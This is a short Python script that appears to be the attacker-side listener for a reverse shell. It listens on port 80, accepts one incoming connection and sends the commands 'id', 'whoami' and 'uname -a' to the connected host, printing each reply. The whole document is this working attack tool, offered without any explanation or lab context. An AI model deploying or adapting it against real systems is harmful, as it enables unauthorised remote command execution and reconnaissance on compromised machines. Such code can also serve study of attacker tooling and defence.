#!/usr/bin/env python3

import socket
import time

HOST = "0.0.0.0"
PORT = 80

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind((HOST, PORT))
server.listen(1)

print(f"[+] Listening on {HOST}:{PORT}")

client, addr = server.accept()

print(f"[+] Connection from {addr}")

time.sleep(2)

commands = [
    "id\n",
    "whoami\n",
    "uname -a\n"
]

for cmd in commands:
    print(f"[+] Sending: {cmd.strip()}")
    client.send(cmd.encode())

    time.sleep(2)

    try:
        data = client.recv(8192)
        print(data.decode(errors="ignore"))
    except:
        break

client.close()
server.close()